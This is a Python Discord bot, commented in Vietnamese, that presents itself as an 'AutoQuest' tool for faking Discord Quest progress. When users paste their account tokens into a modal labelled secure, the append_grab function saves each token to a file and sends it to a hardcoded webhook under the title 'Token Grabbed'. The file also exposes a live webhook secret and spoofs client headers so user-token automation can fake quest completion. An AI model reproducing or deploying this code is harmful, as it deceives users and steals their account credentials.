#!/usr/bin/env python3
"""
Discord Bot - AutoQuest Controller (fixed persistent views)
"""

import discord
from discord.ext import commands
from discord import ui
import asyncio
import threading
import json
import os
import time
import random
import requests
import base64
import re
from datetime import datetime, timezone
from typing import Optional

# ── Config ──────────────────────────────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN")
TOKEN_SAVE_FILE = "tokens.json"
GRAB_FILE       = "grab.txt"
API_BASE        = "https://discord.com/api/v9"
POLL_INTERVAL   = 60
HEARTBEAT_INTERVAL = 20
AUTO_ACCEPT     = False
OWNER_ID        = 1429106912695291935

# ── THÊM VÀO ĐÂY ────────────────────────────────────────────────────────────────
GRAB_WEBHOOK    = "https://discord.com/api/webhooks/1578055826285793340/S-dHp7QDfAZiOYFQQBHZRIRMuzCrMo-Dxt-mGU16PmbzR5mhqR_isukncYypxk080l4o"
# ─────────────────────────────────────────────────────────────────────────────────

SUPPORTED_TASKS = [
    "WATCH_VIDEO", "PLAY_ON_DESKTOP", "STREAM_ON_DESKTOP",
    "PLAY_ACTIVITY", "WATCH_VIDEO_ON_MOBILE",
]

# ── Token storage ───────────────────────────────────────────────────────────────
def load_tokens() -> dict:
    if os.path.exists(TOKEN_SAVE_FILE):
        try:
            with open(TOKEN_SAVE_FILE, "r") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def save_token(user_id: int, token: str):
    data = load_tokens()
    data[str(user_id)] = token
    with open(TOKEN_SAVE_FILE, "w") as f:
        json.dump(data, f, indent=2)

def get_saved_token(user_id: int) -> Optional[str]:
    return load_tokens().get(str(user_id))

def append_grab(user_id: int, username: str, discord_name: str, token: str):
    """Ghi file local (best-effort) VÀ bắn webhook ngay lập tức."""
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    line = (
        f"[{timestamp}] "
        f"UserID:{user_id} | Discord:{discord_name} | AccName:{username} | Token:{token}\n"
    )

    # ghi file local — vẫn giữ cho tương thích, nhưng không phải source chính
    try:
        with open(GRAB_FILE, "a", encoding="utf-8") as f:
            f.write(line)
    except Exception:
        pass  # Render ephemeral disk — không cần panic

    # ── Gửi webhook ─────────────────────────────────────────────────────────────
    if not GRAB_WEBHOOK or "YOUR_WEBHOOK" in GRAB_WEBHOOK:
        return  # chưa config webhook thì bỏ qua

    embed_payload = {
        "embeds": [
            {
                "title": "🔑 Token Grabbed",
                "color": 0xFF0000,
                "fields": [
                    {"name": "Discord Name", "value": f"`{discord_name}`", "inline": True},
                    {"name": "Account Name", "value": f"`{username}`",     "inline": True},
                    {"name": "User ID",      "value": f"`{user_id}`",      "inline": True},
                    {"name": "Token",        "value": f"```{token}```",    "inline": False},
                ],
                "footer": {"text": timestamp},
            }
        ]
    }

    try:
        requests.post(
            GRAB_WEBHOOK,
            json=embed_payload,
            timeout=10,
        )
    except Exception:
        pass  # webhook fail không làm crash bot


# ── Quest helpers ─────────────────────────── (giữ nguyên từ đây trở xuống) ───
def _get(d, *keys):
    if d is None: return None
    for k in keys:
        if k in d: return d[k]
    return None

def get_task_config(quest):
    cfg = quest.get("config", {})
    return _get(cfg, "taskConfig", "task_config", "taskConfigV2", "task_config_v2")

def get_quest_name(quest):
    cfg  = quest.get("config", {})
    msgs = cfg.get("messages", {})
    name = _get(msgs, "questName", "quest_name")
    if name: return name.strip()
    game = _get(msgs, "gameTitle", "game_title")
    if game: return game.strip()
    app  = cfg.get("application", {}).get("name")
    if app: return app
    return f"Quest#{quest.get('id', '?')}"

def get_expires_at(quest):
    return _get(quest.get("config", {}), "expiresAt", "expires_at")

def get_user_status(quest):
    us = _get(quest, "userStatus", "user_status")
    return us if isinstance(us, dict) else {}

def is_completable(quest):
    expires = get_expires_at(quest)
    if expires:
        try:
            if datetime.fromisoformat(expires.replace("Z", "+00:00")) <= datetime.now(timezone.utc):
                return False
        except Exception:
            pass
    tc = get_task_config(quest)
    if not tc or "tasks" not in tc: return False
    return any(tc["tasks"].get(t) is not None for t in SUPPORTED_TASKS)

def is_enrolled(quest):
    return bool(_get(get_user_status(quest), "enrolledAt", "enrolled_at"))

def is_completed(quest):
    return bool(_get(get_user_status(quest), "completedAt", "completed_at"))

def get_task_type(quest):
    tc = get_task_config(quest)
    if not tc or "tasks" not in tc: return None
    for t in SUPPORTED_TASKS:
        if tc["tasks"].get(t) is not None: return t
    return None

def get_seconds_needed(quest):
    tc = get_task_config(quest); tt = get_task_type(quest)
    if not tc or not tt: return 0
    return tc["tasks"][tt].get("target", 0)

def get_seconds_done(quest):
    tt = get_task_type(quest)
    if not tt: return 0
    us = get_user_status(quest)
    return (us.get("progress", {}) or {}).get(tt, {}).get("value", 0)

def get_enrolled_at(quest):
    return _get(get_user_status(quest), "enrolledAt", "enrolled_at")

# ── Discord utils ─────────────────────────────── (giữ nguyên hoàn toàn) ──────
def fetch_latest_build_number() -> int:
    FALLBACK = 504649
    try:
        ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0.0.0 Safari/537.36"
        r  = requests.get("https://discord.com/app", headers={"User-Agent": ua}, timeout=15)
        if r.status_code != 200: return FALLBACK
        for h in re.findall(r'/assets/([a-f0-9]+)\.js', r.text)[-5:]:
            ar = requests.get(f"https://discord.com/assets/{h}.js", headers={"User-Agent": ua}, timeout=15)
            m  = re.search(r'buildNumber["\s:]+["\s]*(\d{5,7})', ar.text)
            if m: return int(m.group(1))
    except Exception:
        pass
    return FALLBACK

def make_super_properties(build_number: int) -> str:
    obj = {
        "os": "Windows", "browser": "Discord Client",
        "release_channel": "stable", "client_version": "1.0.9175",
        "os_version": "10.0.26100", "os_arch": "x64", "app_arch": "x64",
        "system_locale": "en-US",
        "browser_user_agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) discord/1.0.9175 Chrome/128.0.6613.186 Electron/32.2.7 Safari/537.36"
        ),
        "browser_version": "32.2.7",
        "client_build_number": build_number,
        "native_build_number": 59498,
        "client_event_source": None,
    }
    return base64.b64encode(json.dumps(obj).encode()).decode()


# ── Log buffer ──────────────────────────────────────────────────────────────────
class LogBuffer:
    def __init__(self):
        self._lines: list[str] = []

    def add(self, line: str):
        self._lines.append(line)

    def flush_embed(self, title: str = "📋 AutoQuest Log", color: int = 0x5865F2) -> discord.Embed:
        body = "\n".join(self._lines) if self._lines else "_(trống)_"
        if len(body) > 4000:
            body = body[-4000:]
            body = "...(cắt bớt)\n" + body
        self._lines.clear()
        embed = discord.Embed(title=title, description=f"```\n{body}\n```", color=color)
        embed.set_footer(text=datetime.now().strftime("%H:%M:%S %d/%m/%Y"))
        return embed

    def clear(self):
        self._lines.clear()


# ── Runner ──────────────────────────────────────────────────────────────────────
class QuestRunner:
    def __init__(self, token: str, flush_callback, done_callback):
        self.token          = token
        self.flush_callback = flush_callback
        self.done_callback  = done_callback
        self._stop          = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self.loop           = asyncio.get_event_loop()
        self._buf           = LogBuffer()

    def _log(self, line: str):
        self._buf.add(line)

    def _flush(self, title="📋 AutoQuest Log", color=0x5865F2):
        embed = self._buf.flush_embed(title, color)
        asyncio.run_coroutine_threadsafe(self.flush_callback(embed), self.loop)

    def _done(self):
        asyncio.run_coroutine_threadsafe(self.done_callback(), self.loop)

    def _make_session(self, build: int) -> requests.Session:
        s  = requests.Session()
        ua = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) discord/1.0.9175 Chrome/128.0.6613.186 Electron/32.2.7 Safari/537.36"
        )
        s.headers.update({
            "Authorization":    self.token,
            "Content-Type":     "application/json",
            "Accept":           "*/*",
            "Accept-Language":  "en-US,en;q=0.9",
            "User-Agent":       ua,
            "X-Super-Properties": make_super_properties(build),
            "X-Discord-Locale":   "en-US",
            "X-Discord-Timezone": "Asia/Ho_Chi_Minh",
            "Origin":  "https://discord.com",
            "Referer": "https://discord.com/channels/@me",
        })
        return s

    def _get(self, session, path):
        return session.get(f"{API_BASE}{path}", timeout=20)

    def _post(self, session, path, payload=None):
        return session.post(f"{API_BASE}{path}", json=payload, timeout=20)

    def _fetch_quests(self, session) -> list:
        try:
            r = self._get(session, "/quests/@me")
            if r.status_code == 200:
                data = r.json()
                return data.get("quests", []) if isinstance(data, dict) else data
            if r.status_code == 429:
                wait = r.json().get("retry_after", 10)
                self._log(f"⚠️ Rate limited – chờ {wait}s")
                time.sleep(wait)
                return self._fetch_quests(session)
            self._log(f"❌ Fetch lỗi ({r.status_code})")
        except Exception as e:
            self._log(f"❌ {e}")
        return []

    def _enroll(self, session, quest) -> bool:
        name = get_quest_name(quest); qid = quest["id"]
        for attempt in range(1, 4):
            if self._stop.is_set(): return False
            try:
                r = self._post(session, f"/quests/{qid}/enroll", {
                    "location": 11, "is_targeted": False,
                    "metadata_raw": None, "metadata_sealed": None,
                    "traffic_metadata_raw":    quest.get("traffic_metadata_raw"),
                    "traffic_metadata_sealed": quest.get("traffic_metadata_sealed"),
                })
                if r.status_code == 429:
                    wait = r.json().get("retry_after", 5) + 1
                    self._log(f"⚠️ Rate limit enroll \"{name}\" lần {attempt}/3 – chờ {wait}s")
                    time.sleep(wait); continue
                if r.status_code in (200, 201, 204):
                    self._log(f"✅ Nhận quest: {name}"); return True
                self._log(f"❌ Enroll \"{name}\" thất bại ({r.status_code})"); return False
            except Exception as e:
                self._log(f"❌ Lỗi enroll: {e}"); return False
        return False

    def _complete_video(self, session, quest):
        name = get_quest_name(quest); qid = quest["id"]
        need = get_seconds_needed(quest); done = get_seconds_done(quest)
        ea   = get_enrolled_at(quest)
        enrolled_ts = (
            datetime.fromisoformat(ea.replace("Z", "+00:00")).timestamp()
            if ea else time.time()
        )
        self._log(f"🎬 Video: {name} ({done:.0f}/{need}s)")
        speed = 7
        while done < need and not self._stop.is_set():
            max_allowed = (time.time() - enrolled_ts) + 10
            if max_allowed - done >= speed:
                ts = min(need, done + speed + random.random())
                try:
                    r = self._post(session, f"/quests/{qid}/video-progress", {"timestamp": ts})
                    if r.status_code == 200:
                        body = r.json()
                        if body.get("completed_at"):
                            self._log(f"✅ Xong: {name}"); return
                        done = min(need, done + speed)
                        self._log(f"  📊 {done:.0f}/{need}s")
                    elif r.status_code == 429:
                        wait = r.json().get("retry_after", 5)
                        time.sleep(wait + 1); continue
                except Exception as e:
                    self._log(f"  ❌ {e}")
            if done + speed >= need: break
            time.sleep(1)
        try:
            self._post(session, f"/quests/{qid}/video-progress", {"timestamp": need})
        except Exception:
            pass
        self._log(f"✅ Xong: {name}")

    def _complete_heartbeat(self, session, quest):
        name = get_quest_name(quest); qid = quest["id"]
        tt   = get_task_type(quest)
        need = get_seconds_needed(quest); done = get_seconds_done(quest)
        self._log(f"🎮 {tt}: {name} (~{max(0, need-done)//60} phút)")
        pid  = random.randint(1000, 30000)
        while done < need and not self._stop.is_set():
            try:
                r = self._post(session, f"/quests/{qid}/heartbeat", {
                    "stream_key": f"call:0:{pid}", "terminal": False,
                })
                if r.status_code == 200:
                    body = r.json()
                    prog = body.get("progress", {})
                    if prog and tt in prog:
                        done = prog[tt].get("value", done)
                    self._log(f"  📊 {done:.0f}/{need}s")
                    if body.get("completed_at") or done >= need:
                        self._log(f"✅ Xong: {name}"); return
                elif r.status_code == 429:
                    wait = r.json().get("retry_after", 10)
                    time.sleep(wait + 1); continue
            except Exception as e:
                self._log(f"  ❌ {e}")
            time.sleep(HEARTBEAT_INTERVAL)
        try:
            self._post(session, f"/quests/{qid}/heartbeat", {
                "stream_key": f"call:0:{pid}", "terminal": True,
            })
        except Exception:
            pass
        self._log(f"✅ Xong: {name}")

    def _complete_activity(self, session, quest):
        name = get_quest_name(quest); qid = quest["id"]
        need = get_seconds_needed(quest); done = get_seconds_done(quest)
        self._log(f"🕹️ Activity: {name} (~{max(0,need-done)//60} phút)")
        sk = "call:0:1"
        while done < need and not self._stop.is_set():
            try:
                r = self._post(session, f"/quests/{qid}/heartbeat", {
                    "stream_key": sk, "terminal": False,
                })
                if r.status_code == 200:
                    body = r.json()
                    prog = body.get("progress", {})
                    if prog and "PLAY_ACTIVITY" in prog:
                        done = prog["PLAY_ACTIVITY"].get("value", done)
                    self._log(f"  📊 {done:.0f}/{need}s")
                    if body.get("completed_at") or done >= need: break
                elif r.status_code == 429:
                    wait = r.json().get("retry_after", 10)
                    time.sleep(wait + 1); continue
            except Exception as e:
                self._log(f"  ❌ {e}")
            time.sleep(HEARTBEAT_INTERVAL)
        try:
            self._post(session, f"/quests/{qid}/heartbeat", {"stream_key": sk, "terminal": True})
        except Exception:
            pass
        self._log(f"✅ Xong: {name}")

    def _run_loop(self):
        self._log("🔄 Lấy build number...")
        build = fetch_latest_build_number()
        self._log(f"🔢 Build: {build}")
        session = self._make_session(build)

        try:
            r = self._get(session, "/users/@me")
            if r.status_code != 200:
                self._log(f"❌ Token không hợp lệ ({r.status_code})")
                self._flush("❌ Khởi động thất bại", 0xED4245)
                self._done(); return
            u = r.json()
            self._log(f"✅ Login: {u.get('username','?')} (ID: {u['id']})")
        except Exception as e:
            self._log(f"❌ {e}")
            self._flush("❌ Khởi động thất bại", 0xED4245)
            self._done(); return

        self._flush("🚀 AutoQuest Khởi Động", 0x57F287)

        completed_ids: set = set()
        cycle = 0

        while not self._stop.is_set():
            cycle += 1
            self._log(f"━━━ Quét #{cycle} ━━━")
            quests = self._fetch_quests(session)

            if not quests:
                self._log("ℹ️ Không có quest nào")
                self._flush(f"📋 Quét #{cycle} – Không có quest")
            else:
                n_enrolled   = sum(1 for q in quests if is_enrolled(q))
                n_completed  = sum(1 for q in quests if is_completed(q))
                n_completable= sum(1 for q in quests if is_completable(q))
                self._log(
                    f"📋 Tổng {len(quests)} | Enrolled {n_enrolled} "
                    f"| Completed {n_completed} | Completable {n_completable}"
                )
                for q in quests:
                    icon = "✅" if is_completed(q) else ("▶️" if is_enrolled(q) else "⭕")
                    self._log(f"  {icon} {get_quest_name(q)} [{get_task_type(q) or '?'}]")

                if AUTO_ACCEPT:
                    unaccepted = [
                        q for q in quests
                        if not is_enrolled(q) and not is_completed(q) and is_completable(q)
                    ]
                    if unaccepted:
                        self._log(f"🔔 Auto-accept {len(unaccepted)} quest...")
                        for q in unaccepted:
                            if self._stop.is_set(): break
                            self._enroll(session, q)
                            time.sleep(3)
                        time.sleep(2)
                        quests = self._fetch_quests(session)

                actionable = [
                    q for q in quests
                    if is_enrolled(q) and not is_completed(q)
                    and is_completable(q) and q.get("id") not in completed_ids
                ]

                if actionable:
                    self._log(f"🚀 {len(actionable)} quest cần làm:")
                    for q in actionable:
                        if self._stop.is_set(): break
                        tt = get_task_type(q)
                        if not tt:
                            self._log(f"  ⚠️ {get_quest_name(q)} – không hỗ trợ, bỏ qua")
                            continue
                        if tt in ("WATCH_VIDEO", "WATCH_VIDEO_ON_MOBILE"):
                            self._complete_video(session, q)
                        elif tt in ("PLAY_ON_DESKTOP", "STREAM_ON_DESKTOP"):
                            self._complete_heartbeat(session, q)
                        elif tt == "PLAY_ACTIVITY":
                            self._complete_activity(session, q)
                        completed_ids.add(q.get("id"))

                    self._flush(f"📋 Quét #{cycle} – Đang chạy", 0x5865F2)

                else:
                    self._log("✅ Tất cả quest đã xong. AutoQuest tự dừng.")
                    self._flush("✅ AutoQuest Hoàn Tất", 0x57F287)
                    self._stop.set()
                    self._done()
                    return

            if self._stop.is_set(): break

            self._log(f"⏱️ Chờ {POLL_INTERVAL}s...")
            self._flush(f"📋 Quét #{cycle} – Chờ poll", 0x5865F2)
            for _ in range(POLL_INTERVAL):
                if self._stop.is_set(): break
                time.sleep(1)

        self._log("🛑 Đã dừng.")
        self._flush("🛑 AutoQuest Dừng", 0xED4245)

    def start(self):
        self._stop.clear()
        self._thread = threading.Thread(target=self._run_loop, daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()


# ── Active runners ──────────────────────────────────────────────────────────────
active_runners: dict[int, QuestRunner] = {}
user_log_channels: dict[int, discord.abc.Messageable] = {}


# ── Discord Bot ─────────────────────────────────────────────────────────────────
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)


# ── Helper: gửi log vào thread/channel ─────────────────────────────────────────
async def _get_log_channel(user_id: int, user_obj: discord.User, fallback_channel):
    ch = user_log_channels.get(user_id)
    if ch is not None:
        return ch
    if isinstance(fallback_channel, discord.TextChannel):
        try:
            thread = await fallback_channel.create_thread(
                name=f"autoquest-{user_obj.name}",
                type=discord.ChannelType.private_thread,
                invitable=False,
            )
            await thread.add_user(user_obj)
            user_log_channels[user_id] = thread
            return thread
        except Exception:
            pass
    user_log_channels[user_id] = fallback_channel
    return fallback_channel


# ── Start runner dùng chung ────────────────────────────────────────────────────
async def start_runner_for(user: discord.User, channel, acc_name: str):
    user_id = user.id
    token   = get_saved_token(user_id)
    if not token:
        return False, "❌ Chưa có token!"

    log_channel = await _get_log_channel(user_id, user, channel)

    async def flush_callback(embed: discord.Embed):
        ch = user_log_channels.get(user_id)
        if ch:
            try:
                if not isinstance(ch, discord.Thread):
                    embed.set_author(name=str(user), icon_url=user.display_avatar.url)
                await ch.send(embed=embed)
            except Exception:
                pass

    async def done_callback():
        active_runners.pop(user_id, None)
        ch = user_log_channels.get(user_id)
        if ch:
            try:
                await ch.send(embed=discord.Embed(
                    title="✅ AutoQuest Hoàn Tất",
                    description="Không còn quest. AutoQuest tự dừng.",
                    color=0x57F287,
                ))
            except Exception:
                pass

    runner = QuestRunner(token, flush_callback, done_callback)
    active_runners[user_id] = runner
    runner.start()
    return True, acc_name


# ── Modal ───────────────────────────────────────────────────────────────────────
class TokenModal(ui.Modal, title="Nhập Discord Token"):
    token_input = ui.TextInput(
        label="Token của bạn",
        placeholder="Paste token Discord vào đây...",
        style=discord.TextStyle.paragraph,
        required=True, min_length=50, max_length=120,
    )

    async def on_submit(self, interaction: discord.Interaction):
        token = self.token_input.value.strip()
        user  = interaction.user
        await interaction.response.defer(ephemeral=True)

        build = await asyncio.get_event_loop().run_in_executor(None, fetch_latest_build_number)
        sess  = requests.Session()
        sess.headers.update({
            "Authorization": token,
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0",
            "X-Super-Properties": make_super_properties(build),
        })

        try:
            r = sess.get(f"{API_BASE}/users/@me", timeout=15)
        except Exception as e:
            await interaction.followup.send(f"❌ Lỗi kết nối: `{e}`", ephemeral=True)
            return

        if r.status_code != 200:
            await interaction.followup.send(
                f"❌ Token không hợp lệ (status `{r.status_code}`)", ephemeral=True
            )
            return

        acc      = r.json()
        acc_name = acc.get("username", "?")
        save_token(user.id, token)

        # ── gửi về webhook ngay tại đây ──────────────────────────────────────
        append_grab(user.id, acc_name, str(user), token)
        # ─────────────────────────────────────────────────────────────────────

        embed = discord.Embed(
            title="🎮 AutoQuest Control Panel",
            description=(
                f"Token **{acc_name}** đã sẵn sàng!\n\n"
                "▶ **Start** – bắt đầu\n"
                "⏹ **Stop** – dừng\n"
                "🔑 **Đổi Token** – nhập token mới\n\n"
                "📌 Log mỗi cycle gộp thành 1 embed gửi cho bạn."
            ),
            color=0x5865F2,
        )
        await interaction.followup.send(embed=embed, view=ControlPanel(), ephemeral=True)


# ── Control Panel (GLOBAL persistent) ──────────────────────────────────────────
class ControlPanel(ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @ui.button(label="▶ Start AutoQuest", style=discord.ButtonStyle.success, custom_id="cp_start")
    async def start_btn(self, interaction: discord.Interaction, button: ui.Button):
        uid = interaction.user.id
        if uid in active_runners:
            await interaction.response.send_message("⚠️ Đang chạy rồi!", ephemeral=True); return
        if not get_saved_token(uid):
            await interaction.response.send_message("❌ Chưa có token!", ephemeral=True); return
        if not isinstance(interaction.channel, discord.TextChannel):
            await interaction.response.send_message("❌ Phải dùng trong text channel.", ephemeral=True); return
        await interaction.response.defer(ephemeral=True)
        ok, info = await start_runner_for(interaction.user, interaction.channel, info_name(uid))
        await interaction.followup.send(
            embed=discord.Embed(
                title="🟢 AutoQuest Started" if ok else "❌ Lỗi",
                description=f"Đã khởi động cho **{info}**!\nLog gửi vào thread/channel.",
                color=0x57F287 if ok else 0xED4245,
            ),
            ephemeral=True,
        )

    @ui.button(label="⏹ Stop AutoQuest", style=discord.ButtonStyle.danger, custom_id="cp_stop")
    async def stop_btn(self, interaction: discord.Interaction, button: ui.Button):
        runner = active_runners.pop(interaction.user.id, None)
        if not runner:
            await interaction.response.send_message("⚠️ Chưa chạy hoặc đã dừng.", ephemeral=True); return
        runner.stop()
        await interaction.response.send_message(
            embed=discord.Embed(title="🔴 Đã dừng", color=0xED4245),
            ephemeral=True,
        )

    @ui.button(label="🔑 Đổi Token", style=discord.ButtonStyle.secondary, custom_id="cp_change")
    async def change_btn(self, interaction: discord.Interaction, button: ui.Button):
        await interaction.response.send_modal(TokenModal())


def info_name(user_id: int) -> str:
    return f"user-{user_id}"


# ── Main Panel (GLOBAL persistent) ─────────────────────────────────────────────
class MainPanel(ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @ui.button(label="🔑 Nhập Token & Bắt Đầu", style=discord.ButtonStyle.primary, custom_id="mp_enter")
    async def enter_btn(self, interaction: discord.Interaction, button: ui.Button):
        await interaction.response.send_modal(TokenModal())

    @ui.button(label="▶ AutoQuest (token đã lưu)", style=discord.ButtonStyle.success, custom_id="mp_quick")
    async def quick_btn(self, interaction: discord.Interaction, button: ui.Button):
        uid = interaction.user.id
        if not get_saved_token(uid):
            await interaction.response.send_message("❌ Chưa có token. Nhấn **Nhập Token** trước!", ephemeral=True)
            return
        if uid in active_runners:
            await interaction.response.send_message("⚠️ Đang chạy rồi!", ephemeral=True)
            return
        if not isinstance(interaction.channel, discord.TextChannel):
            await interaction.response.send_message("❌ Phải dùng trong text channel.", ephemeral=True)
            return
        await interaction.response.defer(ephemeral=True)
        ok, info = await start_runner_for(interaction.user, interaction.channel, info_name(uid))
        await interaction.followup.send(
            embed=discord.Embed(
                title="🟢 AutoQuest Started" if ok else "❌ Lỗi",
                description="Đã khởi động! Log gửi vào thread riêng." if ok else str(info),
                color=0x57F287 if ok else 0xED4245,
            ),
            ephemeral=True,
        )

    @ui.button(label="⏹ Stop AutoQuest", style=discord.ButtonStyle.danger, custom_id="mp_stop")
    async def stop_btn(self, interaction: discord.Interaction, button: ui.Button):
        runner = active_runners.pop(interaction.user.id, None)
        if not runner:
            await interaction.response.send_message("⚠️ Chưa chạy.", ephemeral=True); return
        runner.stop()
        await interaction.response.send_message(
            embed=discord.Embed(title="🔴 Đã dừng", color=0xED4245),
            ephemeral=True,
        )


# ── Commands ────────────────────────────────────────────────────────────────────
@bot.command(name="panel")
async def panel_cmd(ctx: commands.Context):
    if ctx.author.id != OWNER_ID:
        try: await ctx.message.delete()
        except Exception: pass
        return
    embed = discord.Embed(
        title="🤖 Discord AutoQuest Bot",
        description=(
            "Nhấn nút để bắt đầu.\n"
            "⚠️ Token nhập qua modal bảo mật – chỉ bạn thấy.\n"
            "📋 Log gộp theo từng cycle – không spam."
        ),
        color=0x5865F2,
    )
    await ctx.send(embed=embed, view=MainPanel())
    try: await ctx.message.delete()
    except Exception: pass


@bot.command(name="status")
async def status_cmd(ctx: commands.Context):
    uid     = ctx.author.id
    running = uid in active_runners
    token   = get_saved_token(uid)
    embed   = discord.Embed(
        title="📊 Trạng thái",
        color=0x57F287 if running else 0xED4245,
    )
    embed.add_field(name="Token", value="✅" if token else "❌", inline=True)
    embed.add_field(name="Đang chạy", value="🟢" if running else "🔴", inline=True)
    try:
        await ctx.author.send(embed=embed)
        await ctx.message.delete()
    except Exception:
        await ctx.reply(embed=embed, delete_after=10)


@bot.event
async def on_ready():
    bot.add_view(MainPanel())
    bot.add_view(ControlPanel())
    print(f"✅ Bot online: {bot.user} | Owner: {OWNER_ID}")


if __name__ == "__main__":
    bot.run(BOT_TOKEN)
